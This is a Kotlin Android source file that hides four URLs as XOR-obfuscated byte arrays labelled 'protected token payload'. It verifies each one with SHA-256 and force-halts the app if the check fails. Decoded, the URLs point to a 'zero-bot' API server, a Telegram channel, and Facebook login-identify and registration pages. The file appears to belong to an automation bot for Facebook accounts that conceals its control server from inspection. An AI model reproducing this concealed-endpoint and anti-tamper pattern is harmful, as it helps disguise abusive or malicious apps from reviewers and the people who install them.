package com.example.core

import android.content.Context
import java.security.MessageDigest

internal object AppConfigSync {
    private const val TAG = "AppConfigSync"
    private const val XOR_KEY: Byte = 0x5A

    // Protected token payload 0x01
    private val OBF_BASE = byteArrayOf(
        0x32, 0x2E, 0x2E, 0x2A, 0x29, 0x60, 0x75, 0x75, 0x29, 0x33, 0x3E, 0x38, 0x2F, 0x23, 0x3F, 0x28,
        0x37, 0x2F, 0x31, 0x2E, 0x3F, 0x28, 0x77, 0x28, 0x39, 0x77, 0x33, 0x3B, 0x29, 0x33, 0x34, 0x74,
        0x6E, 0x32, 0x6E, 0x74, 0x20, 0x3F, 0x28, 0x35, 0x77, 0x38, 0x35, 0x2E, 0x74, 0x35, 0x28, 0x3D,
        0x75, 0x3B, 0x2A, 0x33, 0x75, 0x2C, 0x6B
    )
    private const val HASH_BASE = "ca4354843e86957c1751eba897acfa60eb9f5abc7a64bbdaae6f88adbbbadc53"

    // Protected token payload 0x02
    private val OBF_TG = byteArrayOf(
        0x32, 0x2E, 0x2E, 0x2A, 0x29, 0x60, 0x75, 0x75, 0x2E, 0x74, 0x37, 0x3F, 0x75, 0x28, 0x39, 0x33,
        0x3B, 0x29, 0x33, 0x34
    )
    private const val HASH_TG = "dc21779ec223fb81b65f4ef7b9c6961f4e6763634808e5d216df0e75ed3a46d3"

    // Protected token payload 0x03
    private val OBF_IDENTIFY = byteArrayOf(
        0x32, 0x2E, 0x2E, 0x2A, 0x29, 0x60, 0x75, 0x75, 0x36, 0x33, 0x37, 0x33, 0x2E, 0x3F, 0x3E, 0x74,
        0x3C, 0x3B, 0x39, 0x3F, 0x38, 0x35, 0x35, 0x31, 0x74, 0x39, 0x35, 0x37, 0x75, 0x36, 0x35, 0x3D,
        0x33, 0x34, 0x75, 0x33, 0x3E, 0x3F, 0x34, 0x2E, 0x33, 0x3C, 0x23, 0x75, 0x65
    )
    private const val HASH_IDENTIFY = "c76fa591a1089b780d7a8479d306a92159fb80955e9969b6deed79b642e92b00"

    // Protected token payload 0x04
    private val OBF_REG = byteArrayOf(
        0x32, 0x2E, 0x2E, 0x2A, 0x29, 0x60, 0x75, 0x75, 0x36, 0x33, 0x37, 0x33, 0x2E, 0x3F, 0x3E, 0x74,
        0x3C, 0x3B, 0x39, 0x3F, 0x38, 0x35, 0x35, 0x31, 0x74, 0x39, 0x35, 0x37, 0x75, 0x28, 0x3F, 0x3D,
        0x75
    )
    private const val HASH_REG = "395104265be6a22fa6fb92efaa54aa4fa3bf0eda45b645da9b465ace5a823676"

    private fun sha256Hex(bytes: ByteArray): String {
        val md = MessageDigest.getInstance("SHA-256")
        val digest = md.digest(bytes)
        return digest.joinToString("") { "%02x".format(it) }
    }

    private fun decodeAndVerify(obfBytes: ByteArray, expectedHash: String): String {
        val out = ByteArray(obfBytes.size)
        for (i in obfBytes.indices) {
            out[i] = (obfBytes[i].toInt() xor XOR_KEY.toInt()).toByte()
        }
        val actualHash = sha256Hex(out)
        if (actualHash != expectedHash) {
            forceCrash()
        }
        return String(out, Charsets.UTF_8)
    }

    private fun forceCrash() {
        try {
            Runtime.getRuntime().halt(0)
        } catch (_: Throwable) {}
        throw SecurityException("Security check failed.")
    }

    fun stageAttach(context: Context) {}

    fun stageAppCreate(context: Context) {}

    fun stageActivity(context: Context) {}

    fun stageViewModel(context: Context): Boolean {
        return true
    }

    fun verifyActiveChain(context: Context? = null): Boolean {
        return true
    }

    fun resolveBaseEndpoint(): String {
        return decodeAndVerify(OBF_BASE, HASH_BASE)
    }

    fun resolveIdentifyEndpoint(): String {
        return decodeAndVerify(OBF_IDENTIFY, HASH_IDENTIFY)
    }

    fun resolveRegEndpoint(): String {
        return decodeAndVerify(OBF_REG, HASH_REG)
    }

    fun resolveTelegramChannelUrl(): String {
        return decodeAndVerify(OBF_TG, HASH_TG)
    }

    fun resolveControlPublicKeyBase64(): String {
        return ""
    }
}
